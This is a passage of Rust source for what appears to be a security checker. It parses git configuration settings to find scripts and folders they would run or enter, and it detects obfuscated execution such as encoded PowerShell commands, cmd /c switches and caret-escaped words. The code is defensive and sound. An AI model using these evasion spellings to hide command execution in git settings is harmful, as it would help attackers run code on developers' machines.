                .map_or(text.len(), |end| start + 1 + end);
            bodies.push(&text[start + 1..end]);
            at = (end + 1).min(text.len());
            continue;
        }
        at = start + 1;
        if !text[at..].starts_with('(') || text[at..].starts_with("((") {
            continue;
        }
        let mut depth = 0usize;
        let end = text[at..]
            .char_indices()
            .find_map(|(offset, c)| {
                match c {
                    '(' => depth += 1,
                    ')' => depth -= 1,
                    _ => {}
                }
                (depth == 0).then_some(at + offset)
            })
            .unwrap_or(text.len());
        bodies.push(&text[at + 1..end]);
        at = end;
    }
    bodies
}

fn script_words(words: &[CommandWord], scan: PatternScan) -> ScriptWords {
    let found_pattern = || ScriptWords {
        pattern: true,
        ..ScriptWords::default()
    };
    let choices = brace_choices(words);
    let mut plain = std::collections::HashSet::new();
    let mut runs_after_x = false;
    let mut after_x = false;
    let mut watch = ScriptWatch::Program;
    let mut open_groups: Vec<bool> = Vec::new();
    let mut after_choice = 0usize;
    for (at, word) in words.iter().enumerate() {
        if at < after_choice || redirect_part(words, at) {
            continue;
        }
        if word.separator {
            let in_script_path = matches!(
                watch,
                ScriptWatch::Program
                    | ScriptWatch::Code
                    | ScriptWatch::Script { .. }
                    | ScriptWatch::FileOption { value_next: true }
                    | ScriptWatch::RunOption {
                        value_next: true,
                        ..
                    }
            );
            if let Some(end) = choices.get(&at) {
                if in_script_path {
                    return found_pattern();
                }
                after_choice = end + 1;
                continue;
            }
            if word.text.starts_with('(') {
                let part_of_a_path = word.glued || in_script_path;
                open_groups.extend(word.text.bytes().map(|_| part_of_a_path));
            } else if word.text.starts_with(')') {
                let still_open = open_groups.len().saturating_sub(word.text.len());
                let part_of_a_path = open_groups.drain(still_open..).any(|part| part);
                if part_of_a_path
                    && words
                        .get(at + 1)
                        .is_some_and(|next| next.glued && next.text.contains(['/', '\\']))
                {
                    return found_pattern();
                }
            }
            watch = ScriptWatch::Program;
            runs_after_x = false;
            after_x = false;
            continue;
        }
        if scan.finds_inside(word, &watch, after_x) {
            return found_pattern();
        }
        let blank = !word.raw.is_empty() && word.raw.trim().is_empty();
        if blank || redirect_target(words, at) || stream_before_redirect(words, at) {
            continue;
        }
        let lead = word.text.trim_start_matches(['!', '@']);
        runs_after_x |= SUBCOMMANDS_RUNNING_AFTER_X.contains(&lead);
        after_x = runs_after_x && lead == "-x";
        let program = matches!(watch, ScriptWatch::Program | ScriptWatch::Code);
        if program {
            let runs_the_value =
                word.raw.starts_with('$') && word.raw.contains(['/', '\\']) && is_a_pattern(word);
            let case_pattern = open_groups.is_empty()
                && at > 0
                && words[at - 1].text.starts_with(";;")
                && words
                    .get(at + 1)
                    .is_some_and(|next| next.separator && next.text.starts_with(')'));
            let assigned = !runs_the_value
                && (is_assignment(lead) || sets_a_variable(lead, words.get(at + 1)));
            if case_pattern || assigned || matches!(lead, "" | "=") {
                continue;
            }
        }
        let script_word = match watch {
            ScriptWatch::Program | ScriptWatch::Code => {
                scan.names_a_program || (lead.contains('/') && !lead.contains('%'))
            }
            ScriptWatch::Script { .. } => true,
            ScriptWatch::FileOption { value_next } => {
                value_next || short_flags_with(lead, &['f']) || lead.starts_with("--file")
            }
            ScriptWatch::RunOption {
                options,
                value_next,
            } => value_next || options.iter().any(|option| lead.starts_with(option)),
            ScriptWatch::Aliases | ScriptWatch::Words { .. } => false,
        };
        if script_word && pattern_in_a_script_path(words, at, lead, &choices, program) {
            return found_pattern();
        }
        if matches!(
            watch,
            ScriptWatch::FileOption { .. }
                | ScriptWatch::Words {
                    may_run_more: false
                }
        ) {
            plain.insert(at);
        }
        let base = base_program(lead);
        let base = match word.windows_base() {
            Some(name) if names_a_known_program(&name) && !names_a_known_program(&base) => name,
            _ => base,
        };
        watch = word_before_a_script(watch, lead, &base);
    }
    ScriptWords {
        pattern: false,
        plain,
    }
}

fn without_carets(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut chars = text.chars();
    while let Some(c) = chars.next() {
        if c == '^' {
            if let Some(next) = chars.next() {
                out.push(next);
            }
        } else {
            out.push(c);
        }
    }
    out
}

fn deciding_cmd_switch(token: &str) -> Option<char> {
    token.strip_prefix('/')?.split('/').find_map(|switch| {
        let letter = switch.chars().next()?.to_ascii_lowercase();
        matches!(letter, 'c' | 'k' | 'r' | '?').then_some(letter)
    })
}

fn cmd_runs_script(token: &str) -> bool {
    token.starts_with('/')
        && token
            .split('/')
            .any(|switch| matches!(switch.to_ascii_lowercase().as_str(), "c" | "k" | "r"))
}

fn cmd_glued_script(token: &str) -> Option<&str> {
    if !token.starts_with('/') {
        return None;
    }
    token.match_indices('/').find_map(|(at, _)| {
        let rest = &token[at + 1..];
        let switch = rest.chars().next()?;
        let script = &rest[switch.len_utf8()..];
        (matches!(switch.to_ascii_lowercase(), 'c' | 'k' | 'r')
            && !script.is_empty()
            && !script.starts_with('/'))
        .then_some(script)
    })
}

fn shell_option_values(token: &str) -> usize {
    if !shell_option(token) || token.starts_with("--") {
        return 0;
    }
    token[1..]
        .chars()
        .filter(|c| matches!(c, 'o' | 'O'))
        .count()
}

fn shell_option(token: &str) -> bool {
    token.len() > 1 && token != "--" && token.starts_with(['-', '+'])
}

fn is_wrapper(token: &str) -> bool {
    let last = token.trim_start_matches('!');
    !last.is_empty() && last.len() <= 64 && WRAPPERS.contains(&base_program(last).as_str())
}

fn wrapper_next(tokens: &[(String, bool)]) -> Option<usize> {
    let wrapper = base_program(&tokens.first()?.0);
    let with_value: &[&str] = match wrapper.as_str() {
        "exec" => &["-a"],
        "nice" => &["-n", "--adjustment"],
        "timeout" => &["-k", "-s", "--kill-after", "--signal"],
        _ => &[],
    };
    let mut duration = wrapper == "timeout";
    let mut at = 1;
    while let Some((token, _)) = tokens.get(at) {
        at += 1;
        if token == "--" {
            break;
        }
        if token.len() > 1 && token.starts_with('-') {
            if with_value.contains(&token.as_str()) {
                at += 1;
            }
            continue;
        }
        if std::mem::take(&mut duration) {
            continue;
        }
        return Some(at - 1);
    }
    if duration {
        at += 1;
    }
    (at < tokens.len()).then_some(at)
}

fn option_name(token: &str) -> Option<&str> {
    token
        .strip_prefix("--")
        .or_else(|| token.strip_prefix('-'))
        .or_else(|| token.strip_prefix('/'))
}

fn working_directory_option(token: &str) -> Option<Option<String>> {
    let name = option_name(token)?;
    let (name, glued) = match name.split_once([':', '=']) {
        Some((name, value)) => (name, Some(value)),
        None => (name, None),
    };
    let named = name.eq_ignore_ascii_case("wd")
        || name.eq_ignore_ascii_case("working-directory")
        || (name.len() >= 2 && starts_with_ignoring_case("workingdirectory", name));
    named.then(|| glued.map(str::to_owned))
}

fn powershell_script_option(token: &str) -> Option<Option<&str>> {
    let name = option_name(token)?;
    let (name, glued) = match name.split_once([':', '=']) {
        Some((name, value)) => (name, Some(value)),
        None => (name, None),
    };
    let script = !name.is_empty()
        && (starts_with_ignoring_case("command", name)
            || starts_with_ignoring_case("commandwithargs", name)
            || name.eq_ignore_ascii_case("cwa")
            || starts_with_ignoring_case("file", name));
    script.then_some(glued.filter(|value| !value.is_empty()))
}

fn encoded_powershell_option(token: &str) -> bool {
    let Some(name) = option_name(token) else {
        return false;
    };
    let name = name.split([':', '=']).next().unwrap_or_default();
    !name.is_empty()
        && (name.eq_ignore_ascii_case("ec")
            || starts_with_ignoring_case("encodedcommand", name)
            || (name.len() >= "encodeda".len()
                && starts_with_ignoring_case("encodedarguments", name)))
}

fn base_program(program: &str) -> String {
    let program = after_leading(program, b"!");
    if !holds_any(program, &['/', '\\']) {
        return plain_program(program);
    }
    plain_program(program.rsplit(['/', '\\']).next().unwrap_or_default())
}

fn short_options_with_c(token: &str) -> bool {
    token.strip_prefix('-').is_some_and(|flags| {
        !flags.is_empty() && flags.chars().all(|c| c.is_ascii_alphabetic()) && flags.contains('c')
    })
}

fn folder_option(token: &str, program: &str, before_subcommand: bool) -> Option<Option<String>> {
    if let Some(found) = working_directory_option(token) {
        return Some(found);
    }
    if let Some(long) = token.strip_prefix("--") {
        let (name, glued) = match long.split_once('=') {
            Some((name, value)) => (name, Some(value.to_owned())),
            None => (long, None),
        };
        let env_chdir = program == "env" && !name.is_empty() && "chdir".starts_with(name);
        let directory = name.len() >= 2 && "directory".starts_with(name);
        let named = FOLDER_LONG_OPTIONS.contains(&name.to_ascii_lowercase().as_str());
        return match (name, glued) {
            ("chdir" | "git-dir", glued) => Some(glued),
            ("exec-path", Some(value)) => Some(Some(value)),
            (_, glued) if env_chdir || directory || named => Some(glued),
            _ => None,
        };
    }
    let flags = token.strip_prefix('-')?;
    if flags.starts_with('-') || (program == "git" && !before_subcommand) {
        return None;
    }
    let letters: &[char] = match program {
        "cmake" => &['C', 'S', 'B'],
        "just" => &['C', 'd'],
        _ => &['C'],
    };
    let at = flags.find(letters)?;
    if !flags[..at].chars().all(|c| c.is_ascii_alphabetic()) {
        return None;
    }
    let glued = &flags[at + 1..];
    Some((!glued.is_empty()).then(|| glued.to_owned()))
}

#[derive(Default)]
struct FolderWatch {
    folder_next: bool,
    after_start: bool,
    folder_run: bool,
}

const MAX_SETTING_PLACES: usize = 2048;

const MAX_SETTING_BYTES: usize = 16 * 1024;

const MAX_SETTING_WORDS: usize = 512;

const MAX_SETTING_TREE_WORDS: usize = 4096;

impl GitCode {
    fn unsure(&mut self, why: String) {
        if self.unsure.is_none() {
            self.unsure = Some(why);
        }
    }

    fn add_places(&mut self, top: &Path, value: &str, what: &str) {
        for place in expanded_places(top, value, self.quoted_tilde) {
            self.places.push((place, what.to_owned()));
        }
    }

    fn cannot_read(&mut self, what: &str, why: &str) {
        let found = format!("{what}, which {why}");
        self.unsure(found.clone());
        self.too_many.get_or_insert(found);
    }

    fn read_without_the_working_folder(
        &self,
        texts: &[String],
    ) -> std::collections::HashSet<String> {
        let written = texts.first();
        let keeps = |text: &String| keeps_the_working_folder(text, self.names_cmd);
        let exempt = self.cdpath && written.is_some_and(keeps);
        texts
            .iter()
            .filter(|text| exempt && keeps(text))
            .filter_map(|text| Some(without_working_folder(text)).filter(|bare| bare != text))
            .filter(|bare| Some(bare) != written)
            .collect()
    }

    fn judge_readings(&mut self, what: &str, texts: &[String]) {
        if self.too_many.is_some() {
            return;
        }
        let mut reads = std::mem::take(&mut self.script_reads);
        reads.grant(texts.iter().map(String::len).sum());
        let absolute = self.read_without_the_working_folder(texts);
        let separated = read_with_cmd_separators(texts);
        let unticked = read_without_ticks(texts);
        let mut judge = |text: &String| {
            let cdpath = self.cdpath && !absolute.contains(text);
            reads.separated = separated.contains(text);
            reads.unticked = unticked.contains(text);
            unreadable_script(text, 0, cdpath, !self.patterns_judged, &mut reads)
        };
        let found = texts
            .iter()
            .find_map(&mut judge)
            .or_else(|| sets_what_programs_load_in_any_reading(texts.first()?));
        self.script_reads = reads;
        if let Some(why) = found {
            self.cannot_read(what, why);
        }
    }

    fn read_redirected_folders(&mut self, top: &Path, what: &str, texts: &[String]) {
        for text in texts {
            for folder in folders_after_redirects(text) {
                self.folder_place(top, &folder, what);
            }
        }
    }

    fn bare_word(&mut self, top: &Path, word: &str, what: &str, look: bool) {
        if word.is_empty() || word.contains(['/', '\\', ':']) {
            return;
        }
        let Some(names) = self.disk.names_of(top) else {
            self.top_too_full(top, what);
            return;
        };
        let lower = word.to_ascii_lowercase();
        let trimmed = lower.trim_end_matches(['.', ' ']);
        let mut listed: Vec<PathBuf> = names.get(&lower).cloned().unwrap_or_default();
        if trimmed != lower
            && let Some(more) = names.get(trimmed)
        {
            listed.extend(more.iter().cloned());
        }
        if look && self.disk.exists(top, word) {
            self.bare_places.push((top.join(word), what.to_owned()));
        }
        if listed.len() > MAX_SAME_STEM {
            self.top_too_full(top, what);
            return;
        }
        for place in listed {
            self.bare_places.push((place, what.to_owned()));
        }
    }

    fn home_place(&mut self, top: &Path, word: &str, what: &str) {
        if !word.contains(['$', '%']) {
            return;
        }
        if let Some(home) = home_spelling(word) {
            self.add_places(top, &home, what);
        } else if let Some(rest) = git_dir_rest(word) {
            let rest = rest.trim_start_matches(['/', '\\']);
            let dirs = if self.git_dirs.is_empty() {
                vec![top.join(".git")]
            } else {
                self.git_dirs.clone()
            };
            for dir in dirs {
                self.places.push((dir.join(rest), what.to_owned()));
            }
        }
    }

    fn top_too_full(&mut self, top: &Path, what: &str) {
        if self.bare_overflow.contains_key(top) {
            return;
        }
        let why = format!(
            "{what}, which names a bare word while the folder git runs in lists more than {MAX_TOP_NAMES} names"
        );
        self.unsure(why.clone());
        self.bare_too_many.get_or_insert_with(|| why.clone());
        self.bare_overflow.insert(top.to_path_buf(), why);
    }

    fn folder_place(&mut self, top: &Path, token: &str, what: &str) {
        let token = token.trim_start_matches('!');
        if self.folders_named.len() > MAX_SETTING_PLACES
            || !self
                .folder_words_read
                .insert((top.to_path_buf(), token.to_owned()))
        {
            return;
        }
        let mut spellings = vec![token.to_owned()];
        if token.contains('^') {
            spellings.push(without_carets(token));
        }
        let mut folders: Vec<String> = Vec::new();
        for spelling in &spellings {
            let first_part = |text: &str| {
                text.split(SHELL_SEPARATORS)
                    .next()
                    .unwrap_or_default()
                    .trim()
                    .to_owned()
            };
            for folder in [
                without_working_folder(&first_part(spelling)),
                first_part(&without_working_folder(spelling)),
                first_part(spelling),
            ] {
                let folder = folder.trim().to_owned();
                if !folder.is_empty() && !names_the_top(&folder) && !folders.contains(&folder) {
                    folders.push(folder);
                }
            }
        }
        for place in folders
            .iter()
            .flat_map(|folder| expanded_places(top, folder, self.quoted_tilde))
        {
            if !self.folders_named.insert(place.clone()) {
                continue;
            }
            if self.folders_named.len() > MAX_SETTING_PLACES {
                self.too_many.get_or_insert_with(|| {
                    format!("{what}, which changes into more than {MAX_SETTING_PLACES} folders")
                });
                return;
            }
            self.places.push((place, what.to_owned()));
        }
    }

    fn watch_folders(
        &mut self,
        top: &Path,
        what: &str,
        token: &str,
        program: &str,
        before_subcommand: bool,
        watch: &mut FolderWatch,
    ) -> String {
        if std::mem::take(&mut watch.folder_next) {
            if (token.len() > 1 && token.starts_with('-')) || token.eq_ignore_ascii_case("/d") {
                watch.folder_next = true;
            } else {
                self.folder_place(top, token, what);
            }
            if let Some(rest) = start_folder_switch(token).filter(|rest| !rest.is_empty()) {
                self.folder_place(top, rest, what);
            }
        }
        if watch.folder_run {
            self.folder_run_word(top, what, token, watch);
        }
        if token.len() > 1 && holds_any(token, &SHELL_SEPARATORS) {
            for piece in token.split(SHELL_SEPARATORS) {
                let mut fresh = FolderWatch::default();
                self.watch_folders(
                    top,
                    what,
                    piece.trim(),
                    program,
                    before_subcommand,
                    &mut fresh,
                );
            }
        }
        let uncareted = token.contains('^').then(|| without_carets(token));
        let mut token_base = None;
        for spelling in std::iter::once(token).chain(uncareted.as_deref()) {
            let base =
                self.watch_folder_spelling(top, what, spelling, program, before_subcommand, watch);
            token_base.get_or_insert(base);
        }
        token_base.unwrap_or_default()
    }

    fn watch_folder_spelling(
        &mut self,
        top: &Path,
        what: &str,
        token: &str,
        program: &str,
        before_subcommand: bool,
        watch: &mut FolderWatch,
    ) -> String {
        if !token.bytes().any(|b| {
            matches!(
                b.to_ascii_lowercase(),
                b'c' | b'd' | b'l' | b't' | b'v' | b'-' | b'/'
            )
        }) {
            return String::new();
        }
        let base = command_base(token);
        match folder_option(token, program, before_subcommand) {
            Some(Some(folder)) => self.folder_place(top, &folder, what),
            Some(None) => watch.folder_next = true,
            None => {}
        }
        if changes_folder_with(token, &base) {
            watch.folder_next = true;
            watch.folder_run = true;
        }
        if let Some(rest) = glued_folder_change(token) {
            if rest.is_empty() {
                watch.folder_next = true;
            } else {
                self.folder_place(top, rest, what);
                self.folder_place(top, rest.trim_start_matches('.'), what);
                self.folder_place(top, rest.trim_start_matches(['.', '/', '\\']), what);
            }
            watch.folder_run = true;
        }
        if watch.after_start
            && let Some(folder) = start_folder_switch(token)
        {
            if folder.is_empty() {
                watch.folder_next = true;
            } else {
                self.folder_place(top, folder, what);
            }
        }
        if base == "start" {
            watch.after_start = true;
        }
        base
    }

    fn folder_run_word(&mut self, top: &Path, what: &str, token: &str, watch: &mut FolderWatch) {
        if token.is_empty() || token.starts_with(SHELL_SEPARATORS) {
            watch.folder_run = false;
            return;
        }
        if let Some(value) = option_glued_value(token) {
            self.folder_place(top, value, what);
        } else if !token.starts_with('-') && !token.eq_ignore_ascii_case("/d") {
            self.folder_place(top, token, what);
        }
        if token.contains(SHELL_SEPARATORS) {
            watch.folder_run = false;
        }
    }

    fn read_folders(&mut self, top: &Path, what: &str, tokens: &[(String, bool)]) {
        let mut watch = FolderWatch::default();
        for (token, _) in tokens {
            let token = token.trim_start_matches('!');
            self.watch_folders(top, what, token, "env", true, &mut watch);
        }
        self.read_split_folders(top, what, tokens);
    }

    fn read_split_folders(&mut self, top: &Path, what: &str, tokens: &[(String, bool)]) {
        let mut waiting: Vec<(Vec<(String, bool)>, usize)> = splits_by_env(tokens)
            .into_iter()
            .map(|split| (split, 0))
            .collect();
        while let Some((split, depth)) = waiting.pop() {
            let mut watch = FolderWatch::default();
            for (token, _) in &split {
                self.watch_folders(top, what, token, "env", true, &mut watch);
            }
            let inner = splits_by_env(&split);
            if depth >= MAX_ENV_SPLITS && !inner.is_empty() {
                self.cannot_read(what, UNREADABLE_ENV_SPLIT);
                return;
            }
            waiting.extend(inner.into_iter().map(|inner| (inner, depth + 1)));
        }
    }

    fn read_every_word(&mut self, top: &Path, what: &str, value: &str, keep_top: bool) {
        let mut words: Vec<String> = Vec::new();
        let mut texts: Vec<String> = readings_of(value);
        if value.len() > MAX_SETTING_BYTES && texts.len() > 1 + usize::from(value.contains('^')) {
            self.cannot_read(what, "is too long to read in every way a shell can read it");
            texts = std::iter::once(value.to_owned())
                .chain(value.contains('^').then(|| without_carets(value)))
                .collect();
        }
        self.judge_readings(what, &texts);
        let mut split = std::collections::HashSet::new();
        let mut work_left = value
            .len()
            .saturating_mul(MAX_NESTED_SETTINGS)
            .saturating_mul(texts.len());
        for level in 0..=MAX_NESTED_SETTINGS {
            self.read_redirected_folders(top, what, &texts);
            let mut next: Vec<String> = Vec::new();
            for text in &texts {
                words.extend(value_pieces(text));
                let changes_folder = may_change_folder(text);
                let token_sets = [value_tokens(text, false), value_tokens(text, true)];
                let same_tokens = token_sets[0] == token_sets[1];
                for (sh, tokens) in [false, true].into_iter().zip(&token_sets) {
                    if changes_folder && !(sh && same_tokens) {
                        self.read_folders(top, what, tokens);
                    }
                    for (token, _) in tokens {
                        let token = after_leading(token, b"!");
                        let deeper = match token.split_once('=') {
                            Some((key, rest)) => {
                                words.push(rest.to_owned());
                                if splits_again(key) { token } else { rest }
                            }
                            None => token,
                        };
                        words.push(token.to_owned());
                        let deeper = after_leading(deeper, b"!");
                        if sh
                            && deeper != text
                            && splits_again(deeper)
                            && split.insert(deeper.to_owned())
                        {
                            next.push(deeper.to_owned());
                        }
                    }
                }
            }
            if next.is_empty() {
                break;
            }
            let work: usize = next.iter().map(String::len).sum();
            if level == MAX_NESTED_SETTINGS || work > work_left {
                self.too_many.get_or_insert_with(|| {
                    format!("{what}, which nests quotes too deeply to read every word")
                });
                break;
            }
            work_left -= work;
            texts = next;
        }
        let mut seen = std::collections::HashSet::new();
        for word in words {
            if word.is_empty() || (!keep_top && names_the_top(&word)) || seen.contains(&word) {
                continue;
            }
            seen.insert(word.clone());
            self.home_place(top, &word, what);
            if looks_like_path(&word, false) {
                self.every_word_places += 1;
                if self.every_word_places > MAX_SETTING_PLACES {
                    self.too_many.get_or_insert_with(|| {
                        format!("{what}, which names more than {MAX_SETTING_PLACES} files")
                    });
                    continue;
                }
                self.add_places(top, &word, what);
            } else {
                self.bare_word(top, &word, what, false);
            }
        }
    }

    fn read_script(&mut self, top: &Path, what: &str, token: &str) {
        let judged_before = std::mem::replace(&mut self.patterns_judged, true);
        self.read_every_word(top, what, token, false);
        self.patterns_judged = judged_before;
        let whole = token.trim_start_matches('!');
        let after = whole.split_once('=').map(|(_, rest)| rest);
        for word in after.into_iter().chain([whole]) {
            if !looks_like_path(word, false) {
                self.bare_word(top, word, what, true);
            }
        }
    }

    fn read_setting(
        &mut self,
        setting: &SettingValue,
        top: &Path,
        root_key: &str,
        repo: bool,
        aliases: &[String],
    ) {
        let mut found = GitCode {
            disk: std::mem::take(&mut self.disk),
            cdpath: self.cdpath,
            git_dirs: self.git_dirs.clone(),
            ..GitCode::default()
        };
        found.read_value(setting, top, root_key, aliases);
        self.disk = std::mem::take(&mut found.disk);
        for (top, why) in std::mem::take(&mut found.bare_overflow) {
            self.bare_overflow.entry(top).or_insert(why);
        }
        if let Some(why) = found.unsure {
            let slot = match setting.used {
                SettingUse::Always => &mut self.unsure,
                SettingUse::Editor => &mut self.editor_unsure,
                SettingUse::Pager => &mut self.pager_unsure,
            };
            if slot.is_none() {
                *slot = Some(why);
            }
        }
        if repo {
            self.places.extend(found.places);
            if self.too_many.is_none() {
                self.too_many = found.too_many;
            }
        } else {
            self.bare_places.extend(found.places);
            if self.bare_too_many.is_none() {
                self.bare_too_many = found.too_many;
            }
        }
        self.bare_places.extend(found.bare_places);
        if self.bare_too_many.is_none() {
            self.bare_too_many = found.bare_too_many;
        }
    }

    fn read_value(
        &mut self,
        setting: &SettingValue,
        top: &Path,
        root_key: &str,
        aliases: &[String],
    ) {
        self.quoted_tilde |= QUOTED_TILDES
            .iter()
            .any(|sign| setting.value.contains(sign));
        if let Some(plain) = with_plain_dashes(setting.value) {
            let read_plainly = SettingValue {
                name: setting.name.clone(),
                value: &plain,
                ..*setting
            };
            self.read_value(&read_plainly, top, root_key, aliases);
        }
        let name = setting.name.as_str();
        let what = format!("a file the setting {name} runs");
        if setting.no_shell {
            let whole = setting.value.trim().trim_matches(['"', '\'']);
            if looks_like_path(whole, true) {
                self.add_places(top, whole, &what);
                for place in names_beside(whole, PROGRAM_FILE_ENDINGS) {
                    self.add_places(top, &place, &what);
                }
            }
            if setting.command && !program_stays_outside(whole, top, root_key, &mut self.disk) {
                self.unsure(format!(
                    "the setting {name} runs {whole}, which is not known to stay out of the workspace"
                ));
            }
            return;
        }
        let value = setting.value.trim().trim_start_matches('!').trim();
        self.names_cmd = names_the_cmd_program(value) || (setting.depth > 0 && self.names_cmd);
        if gives_the_top_to_a_long_option(value) {
            self.add_places(top, ".", &what);
        }
        let shown: String = value.chars().take(60).collect();
        let words = word_count(value);
        self.words_read = self.words_read.saturating_add(words);
        if value.len() > MAX_SETTING_BYTES
            || words > MAX_SETTING_WORDS
            || self.words_read > MAX_SETTING_TREE_WORDS
        {
            self.unsure(format!(
                "the setting {name} is too long to read word by word ({} bytes, {words} words)",
                value.len()
            ));
            self.read_every_word(top, &what, value, true);
            if self.too_many.is_some() {
                return;
            }
            let words = WordsOf {
                setting,
                top,
                root_key,
                aliases,
                shown: &shown,
                what: &what,
            };
            self.add_loaded_code(&words, &[value.to_owned()], false);
            return;
        }
        let shell_signs = [
            '$', '`', ';', '|', '&', '<', '>', '(', ')', '{', '}', '[', ']', '*', '?', '\n', '\r',
        ];
        let runs_shell_code = [false, true]
            .into_iter()
            .any(|sh| holds_any(&without_quotes_and_escapes(value, sh), &shell_signs))
            || holds_any(value, &['$', '`']);
        if runs_shell_code {
            self.unsure(format!("the setting {name} runs {shown}"));
        }
        let as_sh_reads = value_tokens(value, true);
        let as_written = value_tokens(value, false);
        if runs_shell_code {
            self.read_pieces(top, &what, as_sh_reads.iter().chain(&as_written));
        }
        let mut pieces = value_pieces(value);
        if value.contains('^') {
            pieces.extend(value_pieces(&without_carets(value)));
        }
        for piece in pieces {
            if !names_the_top(&piece) && looks_like_path(&piece, true) {
                self.add_places(top, &piece, &what);
            }
        }
        let words = WordsOf {
            setting,
            top,
            root_key,
            aliases,
            shown: &shown,
            what: &what,
        };
        let stripped = without_working_folder(value);
        let mut token_sets = vec![as_written, as_sh_reads];
        if stripped != value {
            token_sets.push(value_tokens(&stripped, false));
            token_sets.push(value_tokens(&stripped, true));
        }
        let value_readings = readings_of(value);
        self.judge_readings(&what, &value_readings);
        self.add_loaded_code(&words, &value_readings, true);
        self.read_redirected_folders(top, &what, &[value.to_owned()]);
        if runs_shell_code && value_readings.iter().any(|text| names_a_shell(text)) {
            self.unsure(format!("the setting {name} runs a script ({shown})"));
            self.read_every_word(top, &what, value, false);
        }
        let as_named = token_sets.len().min(2);
        let mut readings: Vec<Vec<(String, bool)>> = Vec::new();
        let mut without_folder = std::collections::HashSet::new();
        let exempt = self.cdpath && keeps_the_working_folder(value, self.names_cmd);
        for keep_empty in [false, true] {
            for (set, tokens) in token_sets.iter().enumerate() {
                let reading: Vec<(String, bool)> = tokens
                    .iter()
                    .filter(|(token, _)| keep_empty || !token.is_empty())
                    .cloned()
                    .collect();
                if !readings.contains(&reading) {
                    if exempt && set >= as_named {
                        without_folder.insert(readings.len());
                    }
                    readings.push(reading);
                }
            }
        }
        let cdpath = self.cdpath;
        for (at, reading) in readings.into_iter().enumerate() {
            self.cdpath = cdpath && !without_folder.contains(&at);
            self.read_words(&words, reading);
        }
        self.cdpath = cdpath;
    }

    fn read_pieces<'t>(
        &mut self,
        top: &Path,
        what: &str,
        tokens: impl Iterator<Item = &'t (String, bool)>,
    ) {
        let separators = [
            '$', '`', ';', '|', '&', '<', '>', '(', ')', '{', '}', '\n', '\r',
        ];
        for (token, _) in tokens {
            if !token.contains(separators) {
                continue;
            }
            for piece in token.split(|c| c == '=' || separators.contains(&c)) {
                let piece = piece.trim_start_matches('!');
                if piece.is_empty() {
                    continue;
                }
                if looks_like_path(piece, false) {
                    self.add_places(top, piece, what);
                } else {
                    self.bare_word(top, piece, what, true);
                }
            }
        }
    }

    fn read_command_line_setting(&mut self, words: &WordsOf, spec: &str) {
        let outer = words.setting.name.as_str();
        if words.setting.depth >= MAX_NESTED_SETTINGS {
            self.unsure = Some(format!(
                "the setting {outer} sets git settings more than {MAX_NESTED_SETTINGS} levels deep"
            ));
            self.read_every_word(words.top, words.what, spec, false);
            return;
        }
        let (name, value) = spec.split_once('=').unwrap_or((spec, ""));
        let Some(key) = command_line_key(name, value) else {
            if looks_like_path(value, false) {
                self.add_places(words.top, value, words.what);
            }
            self.unsure(format!(
                "the setting {outer} sets the git setting {name}, which cannot be read"
            ));
            self.read_every_word(words.top, words.what, spec, false);
            return;
        };
        let full = format!("{}.{}", key.section, key.key);
        if matches!(key.section.as_str(), "include" | "includeif")
            || matches!(
                full.as_str(),
                "core.worktree" | "core.excludesfile" | "core.attributesfile" | "core.hookspath"
            )
        {
            if looks_like_path(value, true) {
                self.add_places(words.top, value, words.what);
            }
            self.unsure(format!(
                "the setting {outer} sets {full} for one git command"
            ));
            return;
        }
        let alias = key.section == "alias";
        let alias_body = if alias && !value.trim_start().starts_with('!') {
            format!("git {value}")
        } else {
            value.to_owned()
        };
        let value = alias_body.as_str();
        if !alias && !crate::project_git::runs_programs(&key) {
            if looks_like_path(value, false) {
                self.add_places(words.top, value, words.what);
            }
            return;
        }
        let nested = SettingValue {
            command: names_a_command(&key, value),
            no_shell: no_shell_setting(&key),
            used: words.setting.used,
            name: full,
            value,
            depth: words.setting.depth + 1,
        };
        self.read_value(&nested, words.top, words.root_key, words.aliases);
    }

    fn read_words(&mut self, words: &WordsOf, tokens: Vec<(String, bool)>) {
        let (program_words, split) = env_command(&tokens);
        if split {
            self.read_split_folders(words.top, words.what, &tokens);
        }
        self.read_command_words(words, tokens);
        if split {
            let name = words.setting.name.as_str();
            let shown = words.shown;
            self.unsure(format!(
                "the setting {name} runs {shown}, whose env -S words are split by env itself"
            ));
        }
        if let Some(program_words) = program_words {
            self.read_command_words(words, program_words);
        }
    }

    fn read_command_words(&mut self, words: &WordsOf, tokens: Vec<(String, bool)>) {
        let WordsOf {
            setting,
            top,
            root_key,
            aliases,
            shown,
            what,
        } = *words;
        let name = setting.name.as_str();
        let what = what.to_owned();
        let program = tokens
            .first()
            .map(|(t, _)| t.trim_start_matches('!').to_owned())
            .unwrap_or_default();
        if setting.command && !program_stays_outside(&program, top, root_key, &mut self.disk) {
            self.unsure(format!(
                "the setting {name} runs {shown}, which is not known to stay out of the workspace"
            ));
        }
        let program_name = plain_program(&program);
        let takes_subcommand = SUBCOMMAND_PROGRAMS.contains(&program_name.as_str());
        if setting.command
            && takes_subcommand
            && let Some((sub, _)) = tokens.get(1)
            && !known_subcommand(&program_name, sub.trim_start_matches('!'), aliases)
        {
            self.unsure(format!(
                "the setting {name} runs {shown}, whose {program_name} subcommand is not a known one"
            ));
        }
        let env = is_env(&program);
        let program_base = base_program(&program);
        let mut shell = SHELLS_WITH_SCRIPT_OPTION.contains(&program_base.as_str());
        let mut cmd = program_base == "cmd";
        let mut powershell = POWERSHELL_NAMES.contains(&program_base.as_str());
        let mut after_dashes = false;
        let mut script_next = false;
        let mut script_options = false;
        let mut script_option_value = 0usize;
        let mut config_next = false;
        let mut config_also_next = false;
        let mut option_value_next = false;
        let mut watch = FolderWatch::default();
        let mut before_subcommand = takes_subcommand;
        let cmd_line: Option<Vec<String>> = tokens
            .iter()
            .any(|(token, _)| base_program(token) == "cmd")
            .then(|| tokens.iter().map(|(token, _)| token.clone()).collect());
        let mut cmd_line_read = false;
        for (at, (token, spaced)) in tokens.into_iter().enumerate() {
            let token_base = self.watch_folders(
                top,
                &what,
                &token,
                &program_base,
                before_subcommand,
                &mut watch,
            );
            let word_base = base_program(&token);
            shell |= SHELLS_WITH_SCRIPT_OPTION.contains(&word_base.as_str());
            cmd |= word_base == "cmd";
            powershell |= POWERSHELL_NAMES.contains(&word_base.as_str());
            if std::mem::take(&mut config_next) {
                self.read_command_line_setting(words, &token);
                continue;
            }
            if std::mem::take(&mut config_also_next) {
                self.read_command_line_setting(words, &token);
            }
            if at > 0 && before_subcommand {
                if std::mem::take(&mut option_value_next) {
                    if token == "-c" {
